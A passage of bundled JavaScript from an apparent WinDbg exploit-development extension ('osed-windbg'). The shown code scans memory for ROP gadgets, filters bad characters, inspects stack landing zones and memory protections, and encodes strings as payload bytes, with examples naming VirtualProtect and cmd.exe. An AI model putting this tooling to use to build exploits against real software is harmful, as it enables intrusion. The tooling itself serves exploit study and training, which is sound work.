      return { length: 3, mnemonic: `${name} ${gpReg(decoded.rm, w, ctx)}, ${formatHex(signed < 0 ? signed >>> 0 : imm8)}` };
    }
    if (b0 === 129) {
      const decoded = decodeModRM(bytes, offset + 1, w, ctx);
      if (!decoded || decoded.rm === void 0) return void 0;
      const immediateOffset = offset + 1 + decoded.length;
      const imm = signedDword(bytes, immediateOffset);
      if (imm === void 0) return void 0;
      const op4 = b1 >> 3 & 7;
      return { length: 1 + decoded.length + 4, mnemonic: `${GRP1_NAMES[op4]} ${gpReg(decoded.rm, w, ctx)}, ${formatHex(imm)}` };
    }
    for (const entry of ALU_EAX_IMM32) {
      if (b0 === entry.opcode) {
        if (offset + 4 >= bytes.length) return void 0;
        const imm = bytes[offset + 1] | bytes[offset + 2] << 8 | bytes[offset + 3] << 16 | bytes[offset + 4] << 24 >>> 0;
        return { length: 5, mnemonic: `${entry.name} ${gpReg(0, w, ctx)}, ${formatHex(imm >>> 0)}` };
      }
    }
    return void 0;
  }
  function tryDecodeSequence(bytes, startOffset, targetOffset, maxInsns, arch = "x86") {
    const insns = [];
    let pos = startOffset;
    while (pos < targetOffset && insns.length < maxInsns) {
      const decoded = tryDecodeInsn(bytes, pos, arch);
      if (!decoded) return void 0;
      pos += decoded.length;
      insns.push(decoded);
    }
    return pos === targetOffset ? insns : void 0;
  }
  var PATTERN_SCANNER_PREFIXES = /* @__PURE__ */ new Set(["pop ", "push ", "pushad", "popad", "nop", "xchg eax, "]);
  function isPatternScannerGadget(mnemonic) {
    for (const prefix of PATTERN_SCANNER_PREFIXES) {
      if (mnemonic.startsWith(prefix) || mnemonic === prefix.trimEnd()) return true;
    }
    return false;
  }
  function hasUsefulEffect(insns) {
    if (insns.every((insn) => insn.mnemonic === "nop")) return false;
    if (insns.length === 1 && isPatternScannerGadget(insns[0].mnemonic)) return false;
    return true;
  }
  function dispatchKind(mnemonic) {
    if (mnemonic.startsWith("jmp ")) return "JMP_DISPATCH";
    if (mnemonic.startsWith("call ")) return "CALL_DISPATCH";
    return void 0;
  }
  function isSequentialRetChain(mnemonics) {
    return !mnemonics.some((mnemonic) => dispatchKind(mnemonic) !== void 0);
  }
  function scanBackward(options) {
    var _a, _b, _c;
    const arch = getPointerSize() === 8 ? "x64" : "x86";
    const maxResults = (_a = options.maxResults) != null ? _a : 500;
    const maxInsns = (_b = options.maxInstructionsPerGadget) != null ? _b : 3;
    const maxBack = (_c = options.maxBackwardBytes) != null ? _c : 12;
    const scanOpts = {
      module: options.module,
      executableOnly: true,
      maxResults: 200,
      chunkSize: 16384
    };
    const scope = forEachSection(scanOpts);
    const warnings = scope.warnings.map((w) => w);
    const seen = /* @__PURE__ */ new Set();
    const gadgets = [];
    let terminatorsFound = 0;
    let dispatchFound = 0;
    let nonSequentialRejected = 0;
    for (const section2 of scope.sections) {
      const readAhead = maxBack + 6;
      for (let offset = 0; offset < section2.size; offset += 16384) {
        const chunkStart = section2.start + BigInt(offset);
        const remaining = section2.size - offset;
        const size = Math.min(remaining, 16384 + readAhead);
        const bytes = tryReadMemory(chunkStart, size);
        if (!bytes) continue;
        const scanLimit = Math.min(bytes.length, remaining < 16384 ? remaining : 16384);
        for (let i = 0; i < scanLimit; i++) {
          const standalone = tryDecodeInsn(bytes, i, arch);
          const standaloneKind = standalone ? dispatchKind(standalone.mnemonic) : void 0;
          if (standaloneKind) {
            const addr = chunkStart + BigInt(i);
            const key2 = addr.toString();
            if (!seen.has(key2)) {
              seen.add(key2);
              gadgets.push({ address: addr, mnemonic: standalone.mnemonic, retImm: 0, kind: standaloneKind });
              dispatchFound++;
              if (gadgets.length >= maxResults) {
                return {
                  gadgets,
                  warnings,
                  stats: { terminatorsFound, dispatchFound, nonSequentialRejected, gadgetsDiscovered: gadgets.length, candidateLimit: maxResults, stoppedEarly: 1 }
                };
              }
            }
          }
          let retMnemonic;
          let retImm = 0;
          if (bytes[i] === 195) {
            retMnemonic = "ret";
          } else if (bytes[i] === 194 && i + 2 < bytes.length) {
            retImm = bytes[i + 1] | bytes[i + 2] << 8;
            if (retImm === 0 || retImm > 4096) continue;
            retMnemonic = `ret ${formatHex(retImm)}`;
          } else {
            continue;
          }
          terminatorsFound++;
          const termStart = i;
          const lookBack = Math.min(termStart, maxBack);
          for (let back = 1; back <= lookBack; back++) {
            const candidateStart = termStart - back;
            const insns = tryDecodeSequence(bytes, candidateStart, termStart, maxInsns, arch);
            if (!insns || insns.length === 0) continue;
            if (!hasUsefulEffect(insns)) continue;
            if (!isSequentialRetChain(insns.map((insn) => insn.mnemonic))) {
              nonSequentialRejected++;
              continue;
            }
            const addr = chunkStart + BigInt(candidateStart);
            const key2 = addr.toString();
            if (seen.has(key2)) continue;
            seen.add(key2);
            const parts = insns.map((insn) => insn.mnemonic);
            parts.push(retMnemonic);
            gadgets.push({ address: addr, mnemonic: parts.join(" ; "), retImm, kind: "RET_CHAIN" });
            if (gadgets.length >= maxResults) {
              return {
                gadgets,
                warnings,
                stats: { terminatorsFound, dispatchFound, nonSequentialRejected, gadgetsDiscovered: gadgets.length, candidateLimit: maxResults, stoppedEarly: 1 }
              };
            }
          }
        }
      }
    }
    return {
      gadgets,
      warnings,
      stats: { terminatorsFound, dispatchFound, nonSequentialRejected, gadgetsDiscovered: gadgets.length, candidateLimit: maxResults, stoppedEarly: 0 }
    };
  }

  // src/analysis/live_gadgets.ts
  function discoverLiveGadgets(options = {}) {
    var _a, _b, _c, _d, _e, _f, _g, _h, _i, _j, _k, _l;
    const pointerSize = getPointerSize();
    const patterns = knownPatternsForPointerSize(pointerSize);
    const filter = badcharAddressFilter((_a = options.badchars) != null ? _a : [], pointerSize);
    const maxPerPattern = (_b = options.maxPerPattern) != null ? _b : 40;
    const scanDepth = Math.min(Math.max(maxPerPattern * 20, 1500), 4e3);
    const hits = [];
    const warningSet = /* @__PURE__ */ new Set();
    let scanned = 0;
    let rejected = 0;
    for (const pattern of patterns) {
      const scan = scanPattern(
        {
          module: options.module,
          executableOnly: true,
          maxResults: scanDepth,
          chunkSize: 16384
        },
        Uint8Array.from(pattern.bytes)
      );
      scanned += scan.hits.length;
      for (const warning of scan.warnings) {
        warningSet.add(`${warning.region}: ${warning.message}`);
      }
      const outcome = applyFilters(scan.hits, [filter]);
      rejected += outcome.rejected.length;
      for (const address of outcome.kept.slice(0, maxPerPattern)) {
        hits.push({ mnemonic: pattern.mnemonic, address, module: (_c = findModuleByAddress(address)) == null ? void 0 : _c.name });
      }
    }
    const seenAddresses = new Set(hits.map((h) => h.address.toString()));
    const backward = scanBackward({
      module: options.module,
      maxResults: Math.min(Math.max(Math.floor((_d = options.maxBackwardGadgets) != null ? _d : 1e4), 1), 1e5),
      maxInstructionsPerGadget: Math.min(Math.max(Math.floor((_e = options.maxInstructionsPerGadget) != null ? _e : 6), 1), 12),
      maxBackwardBytes: 12
    });
    for (const w of backward.warnings) warningSet.add(w);
    let backwardAdded = 0;
    for (const gadget of backward.gadgets) {
      const key2 = gadget.address.toString();
      if (seenAddresses.has(key2)) continue;
      seenAddresses.add(key2);
      const outcome = applyFilters([gadget.address], [filter]);
      if (outcome.kept.length === 0) {
        rejected++;
        continue;
      }
      hits.push({ mnemonic: gadget.mnemonic, address: gadget.address, module: (_f = findModuleByAddress(gadget.address)) == null ? void 0 : _f.name });
      backwardAdded++;
    }
    return {
      hits,
      warnings: [...warningSet],
      stats: {
        patterns: patterns.length,
        scanned,
        rejected,
        discovered: hits.length,
        backwardTerminators: (_g = backward.stats.terminatorsFound) != null ? _g : 0,
        backwardDispatch: (_h = backward.stats.dispatchFound) != null ? _h : 0,
        backwardNonSequentialRejected: (_i = backward.stats.nonSequentialRejected) != null ? _i : 0,
        backwardGadgets: backwardAdded,
        backwardRawCandidates: (_j = backward.stats.gadgetsDiscovered) != null ? _j : 0,
        backwardFiltered: Math.max(0, ((_k = backward.stats.gadgetsDiscovered) != null ? _k : 0) - backwardAdded),
        backwardLimit: (_l = backward.stats.candidateLimit) != null ? _l : 0,
        backwardComplete: backward.stats.stoppedEarly === 1 ? 0 : 1
      }
    };
  }

  // src/commands/memory.ts
  function flag(value) {
    return value === null ? "unknown" : value ? "yes" : "no";
  }
  function createMemoryCommand() {
    return {
      name: "memory",
      description: "Inspect normalized memory-region evidence for an address.",
      usage: "dx @$osed().memory(0x41414141)",
      examples: ["dx @$osed().memory(0x41414141)", 'dx @$osed().memory("0012F800")'],
      schema: { address: { type: ["number", "string"], required: true } },
      execute(options) {
        const address = normalizeAddress(options.address);
        const evidence = memoryRegion(address);
        section("Memory Evidence");
        info(`Address: ${formatAddress(address, 8)}`);
        table(
          [
            { key: "read", header: "Read" },
            { key: "write", header: "Write" },
            { key: "exec", header: "Exec" },
            { key: "guard", header: "Guard" },
            { key: "noAccess", header: "No access" },
            { key: "commit", header: "Committed" },
            { key: "type", header: "Type" }
          ],
          [{
            read: flag(evidence.readable),
            write: flag(evidence.writable),
            exec: flag(evidence.executable),
            guard: flag(evidence.guarded),
            noAccess: flag(evidence.noAccess),
            commit: flag(evidence.committed),
            type: evidence.regionType
          }]
        );
        for (const warning of evidence.warnings) warn(warning);
        return { command: "memory", args: options, success: true, findings: [serializeMemoryRegionEvidence(evidence)], warnings: evidence.warnings, errors: [] };
      }
    };
  }

  // src/commands/landing.ts
  function landingDxRows(evidence) {
    return evidence.observations.map((item) => {
      var _a, _b, _c;
      return {
        Observation: item.kind,
        Address: (_a = item.address) != null ? _a : "",
        Length: (_c = (_b = item.length) == null ? void 0 : _b.toString()) != null ? _c : "",
        Confidence: item.confidence.toFixed(2)
      };
    });
  }
  function createLandingCommand() {
    return {
      name: "landing",
      description: "Analyze exploit-relevant evidence at ESP/RSP or an explicit address.",
      usage: "dx @$osed().landing()",
      examples: ["dx @$osed().landing()", "dx @$osed().landing(0x0012F800)"],
      schema: { address: { type: ["number", "string"] } },
      execute(options) {
        const address = options.address === void 0 ? void 0 : normalizeAddress(options.address);
        const evidence = landing(address);
        section("Landing Evidence");
        if (evidence.address !== void 0) info(`Address: ${formatAddress(evidence.address, 8)}`);
        table(
          [
            { key: "kind", header: "Observation" },
            { key: "address", header: "Address" },
            { key: "length", header: "Length" },
            { key: "confidence", header: "Confidence" }
          ],
          evidence.observations.map((item) => {
            var _a, _b;
            return {
              kind: item.kind,
              address: item.address === void 0 ? "" : formatAddress(item.address, 8),
              length: (_b = (_a = item.length) == null ? void 0 : _a.toString()) != null ? _b : "",
              confidence: item.confidence.toFixed(2)
            };
          })
        );
        info(evidence.recommendation);
        const available = evidence.address !== void 0;
        return {
          command: "landing",
          args: options,
          success: available,
          findings: [serializeLandingEvidence(evidence)],
          warnings: available ? [] : [evidence.recommendation],
          errors: []
        };
      }
    };
  }

  // src/logic/math_logic.ts
  var VALID_BITS = /* @__PURE__ */ new Set([8, 16, 32, 64]);
  function normalizeMathBits(value) {
    const bits = value === void 0 ? 32 : value;
    if (typeof bits !== "number" || !Number.isInteger(bits) || !VALID_BITS.has(bits)) {
      throw new Error("bits must be one of: 8, 16, 32, 64.");
    }
    return bits;
  }
  function parseMathValue(value) {
    if (typeof value === "bigint") return value;
    if (typeof value === "number") {
      if (!Number.isFinite(value) || !Number.isInteger(value)) {
        throw new Error("value must be an integer.");
      }
      return BigInt(value);
    }
    if (typeof value !== "string") {
      throw new Error("value must be an integer, bigint, decimal string, or hex string.");
    }
    const text = value.trim().replace(/`/g, "");
    if (/^-?0x[0-9a-f]+$/i.test(text)) {
      const negative = text.startsWith("-");
      const hex4 = negative ? text.slice(3) : text.slice(2);
      const parsed = BigInt(`0x${hex4}`);
      return negative ? -parsed : parsed;
    }
    if (/^-?[0-9]+$/.test(text)) {
      return BigInt(text);
    }
    if (/^[0-9a-f]+$/i.test(text) && /[a-f]/i.test(text)) {
      return BigInt(`0x${text}`);
    }
    throw new Error("value strings must be decimal or hex, e.g. -42, 0xFFFFFFD6, or FFD6.");
  }
  function analyzeMathValue(rawValue, rawBits) {
    const bits = normalizeMathBits(rawBits);
    const value = parseMathValue(rawValue);
    const modulus = BigInt(1) << BigInt(bits);
    const mask = modulus - BigInt(1);
    const unsigned = value & mask;
    const signBit = BigInt(1) << BigInt(bits - 1);
    const signed = (unsigned & signBit) !== BigInt(0) ? unsigned - modulus : unsigned;
    const width = bits / 4;
    const byteCount = bits / 8;
    const hex4 = `0x${unsigned.toString(16).toUpperCase().padStart(width, "0")}`;
    const littleEndianBytes = [];
    for (let i = 0; i < byteCount; i += 1) {
      const byte = Number(unsigned >> BigInt(i * 8) & BigInt(255));
      littleEndianBytes.push(byte.toString(16).toUpperCase().padStart(2, "0"));
    }
    return {
      input: typeof rawValue === "string" ? rawValue : value.toString(),
      bits,
      hex: hex4,
      unsigned: unsigned.toString(),
      signed: signed.toString(),
      littleEndianBytes: littleEndianBytes.join(" "),
      twosComplement: hex4
    };
  }

  // src/commands/math.ts
  function createMathCommand() {
    return {
      name: "math",
      description: "Format an integer as hex, signed, unsigned, little-endian bytes, and two's complement.",
      usage: "dx @$osed().math(value, bits?)",
      examples: [
        "dx @$osed().math(0xFFFFFFD6)",
        "dx @$osed().math(-42, 32)",
        "dx @$osed().math(0x625011D3, 32)"
      ],
      schema: {
        value: { type: ["number", "string"], required: true },
        bits: { type: "number", default: 32 }
      },
      execute(options) {
        const evidence = analyzeMathValue(options.value, options.bits);
        section("Math");
        table(
          [
            { key: "field", header: "Field", width: 18 },
            { key: "value", header: "Value", width: 24 }
          ],
          [
            { field: "Input", value: evidence.input },
            { field: "Bits", value: evidence.bits.toString() },
            { field: "Hex", value: evidence.hex },
            { field: "Unsigned", value: evidence.unsigned },
            { field: "Signed", value: evidence.signed },
            { field: "Little-endian", value: evidence.littleEndianBytes },
            { field: "Two's complement", value: evidence.twosComplement }
          ]
        );
        return {
          command: "math",
          args: options,
          success: true,
          findings: [evidence],
          warnings: [],
          errors: []
        };
      }
    };
  }

  // src/commands/version.ts
  function createVersionCommand() {
    return {
      name: "version",
      description: "Show the loaded osed-windbg build identity.",
      usage: "dx @$osed().version()",
      examples: ["dx @$osed().version()", 'dx @$osed().help("version")'],
      schema: {},
      execute(options) {
        const info2 = getVersionInfo();
        const rows = [
          { Field: "Name", Value: info2.name },
          { Field: "Version", Value: info2.version },
          { Field: "BuildTime", Value: info2.buildTime },
          { Field: "GitCommit", Value: info2.gitCommit },
          { Field: "GitDirty", Value: info2.gitDirty ? "yes" : "no" }
        ];
        section("OSED Version");
        table(
          [
            { key: "Field", header: "Field" },
            { key: "Value", header: "Value" }
          ],
          rows
        );
        return {
          command: "version",
          args: options,
          success: true,
          findings: [info2],
          warnings: [],
          errors: []
        };
      }
    };
  }

  // src/commands/strings.ts
  var DEFAULT_MAX_READ = 256;
  var DEFAULT_MAX_RESULTS = 50;
  function normalizeEncoding(value, fallback = "ascii") {
    const text = String(value != null ? value : fallback).trim().toLowerCase();
    if (text === "ascii" || text === "ansi") {
      return "ascii";
    }
    if (text === "utf16" || text === "utf-16" || text === "utf16le" || text === "wide") {
      return "utf16le";
    }
    throw new Error("encoding must be ascii or utf16le.");
  }
  function normalizeFindEncoding(value) {
    const text = String(value != null ? value : "both").trim().toLowerCase();
    if (text === "both") {
      return "both";
    }
    return normalizeEncoding(text);
  }
  function byteToPython(byte) {
    if (byte >= 32 && byte <= 126 && byte !== 34 && byte !== 92) {
      return String.fromCharCode(byte);
    }
    if (byte === 34) return '\\"';
    if (byte === 92) return "\\\\";
    return `\\x${byte.toString(16).padStart(2, "0")}`;
  }
  function bytesToPython2(bytes) {
    return `b"${bytes.map(byteToPython).join("")}"`;
  }
  function bytesToHex2(bytes) {
    return bytes.map((byte) => byte.toString(16).toUpperCase().padStart(2, "0")).join(" ");
  }
  function littleEndianPointer(address, pointerSize) {
    const bytes = [];
    for (let i = 0; i < pointerSize; i += 1) {
      bytes.push(Number(address >> BigInt(i * 8) & BigInt(255)));
    }
    return bytes;
  }
  function encodeText(text, encoding, terminator = false) {
    const bytes = [];
    if (encoding === "ascii") {
      for (let i = 0; i < text.length; i += 1) {
        const code = text.charCodeAt(i);
        if (code > 127) {
          throw new Error("ASCII strings may only contain 0x00..0x7F characters.");
        }
        bytes.push(code & 255);
      }
      if (terminator) bytes.push(0);
      return bytes;
    }
    for (let i = 0; i < text.length; i += 1) {
      const code = text.charCodeAt(i);
      bytes.push(code & 255, code >>> 8 & 255);
    }
    if (terminator) bytes.push(0, 0);
    return bytes;
  }
  function decodeBytes(bytes, encoding) {
    if (encoding === "ascii") {
      const chars2 = [];
      for (let i = 0; i < bytes.length; i += 1) {
        if (bytes[i] === 0) {
          return { text: chars2.join(""), length: i, terminated: true };
        }
        chars2.push(String.fromCharCode(bytes[i]));
      }
      return { text: chars2.join(""), length: bytes.length, terminated: false };
    }
    const chars = [];
    const evenLength = bytes.length - bytes.length % 2;
    for (let i = 0; i < evenLength; i += 2) {
      const code = bytes[i] | bytes[i + 1] << 8;
      if (code === 0) {
        return { text: chars.join(""), length: i, terminated: true };
      }
      chars.push(String.fromCharCode(code));
    }
    return { text: chars.join(""), length: evenLength, terminated: false };
  }
  function addressRow(address, pointerSize) {
    return formatAddress(address, pointerSize);
  }
  function moduleOffset(address) {
    const moduleInfo = findModuleByAddress(address);
    if (!moduleInfo) {
      return "n/a";
    }
    return `${moduleInfo.name}+0x${(address - moduleInfo.base).toString(16).toUpperCase()}`;
  }
  function readContext(address, pointerSize) {
    const before = BigInt(4);
    const start = address >= before ? address - before : BigInt(0);
    const bytes = tryReadMemory(start, pointerSize + 8);
    return bytes ? bytesToHex2(Array.from(bytes)) : "unreadable";
  }
  function findStringOccurrences(text, module, encoding, maxResults) {
    const encodings = encoding === "both" ? ["ascii", "utf16le"] : [encoding];
    const findings = [];
    const warnings = [];
    const seen = /* @__PURE__ */ new Set();
    for (const selected of encodings) {
      const pattern = Uint8Array.from(encodeText(text, selected, false));
      if (pattern.length === 0) {
        throw new Error("text must not be empty.");
      }
      const scan = scanPattern(
        {
          module,
          executableOnly: false,
          maxResults: Math.max(0, maxResults - findings.length),
          chunkSize: 16384
        },
        pattern
      );
      for (const address of scan.hits) {
        const key2 = `${address.toString()}:${selected}`;
        if (seen.has(key2)) {
          continue;
        }
        seen.add(key2);
        findings.push({ address, encoding: selected, text });
      }
      warnings.push(...scan.warnings.map((warning) => `${warning.region}: ${warning.message}`));
      if (findings.length >= maxResults) {
        break;
      }
    }
    return { findings: findings.slice(0, maxResults), warnings };
  }
  function parseAddressCandidate(value) {
    if (typeof value === "number") {
      return normalizeAddress(value);
    }
    if (typeof value !== "string") {
      return void 0;
    }
    const text = value.trim();
    if (/^(0x)?[0-9a-f`]+$/i.test(text)) {
      return normalizeAddress(text.replace(/`/g, ""));
    }
    return void 0;
  }
  function createStringCommands() {
    const readString = {
      name: "str_read",
      description: "Read a null-terminated ASCII or UTF-16LE string from memory.",
      usage: "dx @$osed().str.read(address, max?, encoding?)",
      examples: [
        "dx @$osed().str.read(0x0019F920)",
        'dx @$osed().str.read(0x0019F920, 128, "utf16le")'
      ],
      schema: {
        address: { type: ["number", "string"], required: true },
        max: { type: "number", min: 1, max: 4096, default: DEFAULT_MAX_READ },
        encoding: { type: "string", default: "ascii" }
      },
      execute(options) {
        const pointerSize = getPointerSize();
        const address = normalizeAddress(options.address);
        const max = options.max;
        const encoding = normalizeEncoding(options.encoding);
        const bytes = tryReadMemory(address, max);
        if (!bytes) {
          throw new Error(`Could not read ${max} bytes at ${addressRow(address, pointerSize)}.`);
        }
        const decoded = decodeBytes(bytes, encoding);
        const finding = {
          address,
          encoding,
          text: decoded.text,
          length: decoded.length,
          terminated: decoded.terminated
        };
        section("String Read");
        info(`Address:    ${addressRow(address, pointerSize)}`);
        info(`Encoding:   ${encoding}`);
        info(`Length:     ${decoded.length} bytes`);
        info(`Terminated: ${decoded.terminated ? "yes" : "no"}`);
        print(decoded.text);
        return {
          command: "str_read",
          args: options,
          success: true,
          findings: [finding],
          warnings: decoded.terminated ? [] : [`No terminator found within ${max} bytes.`],
          errors: []
        };
      }
    };
    const findString = {
      name: "str_find",
      description: "Find ASCII and/or UTF-16LE string bytes in loaded module sections.",
      usage: "dx @$osed().str.find(text, module?, encoding?, maxResults?)",
      examples: [
        'dx @$osed().str.find("VirtualProtect")',
        'dx @$osed().str.find("cmd.exe", "target", "ascii", 25)'
      ],
      schema: {
        text: { type: "string", required: true },
        module: { type: "string" },
        encoding: { type: "string", default: "both" },
        maxResults: { type: "number", min: 1, max: 200, default: DEFAULT_MAX_RESULTS }
      },
      execute(options) {
        const text = options.text;
        const module = options.module;
        const encoding = normalizeFindEncoding(options.encoding);
        const maxResults = options.maxResults;
        const pointerSize = getPointerSize();
        const { findings, warnings } = findStringOccurrences(text, module, encoding, maxResults);
        const rows = findings.slice(0, maxResults).map((finding) => ({
          address: addressRow(finding.address, pointerSize),
          encoding: finding.encoding,
          python: `0x${finding.address.toString(16).toUpperCase()}`
        }));
        section("String Find");
        info(`Text:     ${text}`);
        info(`Encoding: ${encoding}`);
        table(
          [
            { key: "address", header: "Address", width: 18 },
            { key: "encoding", header: "Encoding", width: 9 },
            { key: "python", header: "Python", width: 14 }
          ],
          rows
        );
        return {
          command: "str_find",
          args: options,
          success: true,
          findings: findings.slice(0, maxResults),
          warnings,
          errors: [],
          stats: { results: Math.min(findings.length, maxResults) }
        };
      }
    };
    const refsString = {
      name: "str_refs",
      description: "Find executable absolute-pointer references to a string address or literal.",
      usage: "dx @$osed().str.refs(target, module?, encoding?, maxResults?)",
      examples: [
        'dx @$osed().str.refs("VirtualProtect")',
        'dx @$osed().str.refs(0x00403080, "target", "ascii", 25)'
      ],
      schema: {
        target: { type: ["number", "string"], required: true },
        module: { type: "string" },
        encoding: { type: "string", default: "both" },
        maxResults: { type: "number", min: 1, max: 200, default: DEFAULT_MAX_RESULTS }
      },
      execute(options) {
        const target = options.target;
        const module = options.module;
        const encoding = normalizeFindEncoding(options.encoding);
        const maxResults = options.maxResults;
        const pointerSize = getPointerSize();
        const warnings = [];
        const strings = [];
        const explicitAddress = parseAddressCandidate(target);
        if (pointerSize === 8) {
          warnings.push("str.refs scans absolute 64-bit pointer bytes on x64; RIP-relative references are not covered.");
        }
        if (explicitAddress !== void 0) {
          strings.push({ address: explicitAddress });
        } else if (typeof target === "string") {
          const found = findStringOccurrences(target, module, encoding, maxResults);
          strings.push(...found.findings);
          warnings.push(...found.warnings);
        } else {
          throw new Error("target must be an address or string literal.");
        }
        const findings = [];
        const seenRefs = /* @__PURE__ */ new Set();
        for (const stringHit of strings) {
          if (findings.length >= maxResults) {
            break;
          }
          const pointerBytes = littleEndianPointer(stringHit.address, pointerSize);
          const scan = scanPattern(
            {
              module,
              executableOnly: true,
              maxResults: Math.max(0, maxResults - findings.length),
              chunkSize: 16384
            },
            Uint8Array.from(pointerBytes)
          );
          warnings.push(...scan.warnings.map((warning) => `${warning.region}: ${warning.message}`));
          for (const refAddress of scan.hits) {
            const key2 = `${refAddress.toString()}:${stringHit.address.toString()}`;
            if (seenRefs.has(key2)) {
              continue;
            }
            seenRefs.add(key2);
            findings.push({
              refAddress,
              stringAddress: stringHit.address,
              moduleOffset: moduleOffset(refAddress),
              encoding: stringHit.encoding,
              text: stringHit.text,
              pointerBytes,
              contextBytes: readContext(refAddress, pointerSize)
            });
            if (findings.length >= maxResults) {
              break;
            }
          }
        }
        const rows = findings.map((finding) => {
          var _a;
          return {
            ref: addressRow(finding.refAddress, pointerSize),
            string: addressRow(finding.stringAddress, pointerSize),
            module: finding.moduleOffset,
            encoding: (_a = finding.encoding) != null ? _a : "address",
            context: finding.contextBytes
          };
        });
        section("String References");
        info(`Target: ${String(target)}`);
        table(
          [
            { key: "ref", header: "Ref", width: 18 },
            { key: "string", header: "String", width: 18 },
            { key: "module", header: "Module+Offset", width: 22 },
            { key: "encoding", header: "Encoding", width: 9 },
            { key: "context", header: "Context" }
          ],
          rows
        );
        return {
          command: "str_refs",
          args: options,
          success: true,
          findings,
          warnings,
          errors: [],
          stats: { strings: strings.length, results: findings.length }
        };
      }
    };
    const stringBytes = {
      name: "str_bytes",
      description: "Encode text as payload bytes and report bad-character hits.",
      usage: "dx @$osed().str.bytes(text, encoding?, terminator?, exclude?)",
      examples: [
        'dx @$osed().str.bytes("cmd.exe")',
        'dx @$osed().str.bytes("W00T", "ascii", true, "00 0A 0D")'
      ],
      schema: {
        text: { type: "string", required: true },
        encoding: { type: "string", default: "ascii" },
        terminator: { type: "boolean", default: false },
        exclude: { type: "array", elementType: "number", default: [0, 10, 13] }
      },
      execute(options) {
        var _a;
        const text = options.text;
        const encoding = normalizeEncoding(options.encoding);
        const terminator = options.terminator;
        const normalizedExclude = normalizeByteArray((_a = options.exclude) != null ? _a : [0, 10, 13]);
        const exclude = new Set(normalizedExclude.values);
        const bytes = encodeText(text, encoding, terminator);
        const badchars = bytes.map((byte, offset) => ({ byte, offset })).filter((entry) => exclude.has(entry.byte));
        const warnings = normalizedExclude.warning ? [normalizedExclude.warning] : [];
        section("String Bytes");
        info(`Encoding:   ${encoding}`);
        info(`Terminator: ${terminator ? "yes" : "no"}`);
        info(`Length:     ${bytes.length} bytes`);
        print(bytesToHex2(bytes));
        print(bytesToPython2(bytes));
        if (badchars.length > 0) {
          warn(`Bad characters: ${badchars.map((entry) => `${formatHexByte(entry.byte)}@${entry.offset}`).join(", ")}`);
        }
        return {
          command: "str_bytes",
          args: options,
          success: true,
          findings: [{ text, encoding, terminator, bytes, python: bytesToPython2(bytes), badchars }],
          warnings,
          errors: []
        };
      }
    };
    return [readString, findString, refsString, stringBytes];
  }

  // src/analysis/stack_evidence.ts
  var controlledRanges = [];
  function setControlledStackRanges(ranges) {
    controlledRanges = ranges.map((range) => __spreadValues({}, range));
  }
  function getControlledStackRanges() {
    return controlledRanges.map((range) => __spreadValues({}, range));
  }
  function controlledRangeForSlot(address, pointerSize, ranges = controlledRanges) {
    const end = address + BigInt(pointerSize);
    return ranges.find((range) => address >= range.start && end <= range.end);
  }

  // src/commands/find_stack_bytes.ts
  function stackBounds2(pointerSize) {
    if (pointerSize !== 4) {
      return {};
    }
    const teb = resolveTeb32Address(host.currentThread);
    if (!teb) {
      return {};
    }
    try {
      return {
        base: readPointer(teb + BigInt(4), 4),
        limit: readPointer(teb + BigInt(8), 4)
      };
    } catch (_error) {
      return {};
    }
  }
  function findPattern(buffer, pattern, maxResults) {
    const hits = [];
    if (pattern.length === 0 || buffer.length < pattern.length) {
      return hits;
    }
    const last = buffer.length - pattern.length;
    for (let i = 0; i <= last; i += 1) {
      let match = true;
      for (let j = 0; j < pattern.length; j += 1) {
        if (buffer[i + j] !== pattern[j]) {
          match = false;
          break;
        }
      }
      if (match) {
        hits.push(i);
        if (hits.length >= maxResults) {
          break;
        }
      }
    }
    return hits;
  }
  function createFindStackBytesCommand() {
    return {
      name: "find_stack_bytes",
      description: "Find byte sequence hits in the current thread stack only.",
      usage: "dx @$osed().find_stack_bytes(bytes, maxResults?, stackBytes?, mode?)",
      examples: [
        'dx @$osed().find_stack_bytes("43 43 43 43")',
        'dx @$osed().find_stack_bytes("43 43 43 43", 20, 4096)',
        'dx @$osed().find_stack_bytes("43", 20, 4096, "runs")'
      ],
      schema: {
        bytes: { type: "array", elementType: "number", required: true },
        maxResults: { type: "number", min: 1, max: 200, default: 50 },
        stackBytes: { type: "number", min: 16, max: 1048576 },
        mode: { type: "string", enum: ["runs"] }
      },
      execute(options) {
        var _a, _b;
        const bytes = options.bytes;
        if (bytes.length === 0 || bytes.some((value) => !Number.isInteger(value) || value < 0 || value > 255)) {
          throw new Error("bytes must contain 0x00..0xFF integers.");
        }
        const pointerSize = getPointerSize();
        const regs = readRegisters(pointerSize);
        if (regs.sp === void 0) {
          throw new Error("Stack pointer is unavailable.");
        }
        const bounds = stackBounds2(pointerSize);
        let searchBytes = options.stackBytes;
        const warnings = [];
        if (searchBytes === void 0 && bounds.base !== void 0 && bounds.base > regs.sp) {
          searchBytes = Number(bounds.base - regs.sp);
        }
        if (searchBytes === void 0) {
          searchBytes = 4096;
          warnings.push("Stack bounds unavailable; defaulted to a 4096-byte search window from SP.");
        }
        if (bounds.base !== void 0 && bounds.base > regs.sp) {
          const maxToBase = Number(bounds.base - regs.sp);
          if (searchBytes > maxToBase) {
            searchBytes = maxToBase;
            warnings.push("stackBytes exceeded StackBase and was clamped to the current thread stack range.");
          }
        }
        const buffer = readMemory(regs.sp, searchBytes);
        const pattern = Uint8Array.from(bytes);
        const runsMode = options.mode === "runs";
        if (runsMode && pattern.length !== 1) {
          throw new Error('runs mode requires exactly one byte, for example find_stack_bytes("43", 2000, 4096, "runs").');
        }
        if (runsMode) {
          const runs = findByteRuns(buffer, pattern[0], options.maxResults);
          setControlledStackRanges(runs.map((run) => ({
            start: regs.sp + BigInt(run.start),
            end: regs.sp + BigInt(run.end),
            source: "find_stack_bytes",
            detail: `find_stack_bytes run; byte=${formatHexByte(run.byte)}; ${run.end - run.start} bytes`
          })));
          section("Stack Byte Runs");
          info(`Start: ${formatAddress(regs.sp, pointerSize)} (${((_a = regs.spName) != null ? _a : "sp").toUpperCase()})`);
          info(`Searched ${searchBytes} byte(s) in the current thread stack.`);
          table(
            [
              { key: "start", header: "Start", width: 18 },
              { key: "end", header: "End", width: 18 },
              { key: "length", header: "Length", width: 9 },
              { key: "byte", header: "Byte", width: 6 },
              { key: "offset", header: "SP Offset", width: 12 }
            ],
            runs.map((run) => ({
              start: formatAddress(regs.sp + BigInt(run.start), pointerSize),
              end: formatAddress(regs.sp + BigInt(run.end - 1), pointerSize),
              length: `${run.end - run.start}`,
              byte: formatHexByte(run.byte),
              offset: `+0x${run.start.toString(16).toUpperCase()}`
            }))
          );
          const first = runs[0];
          if (first) {
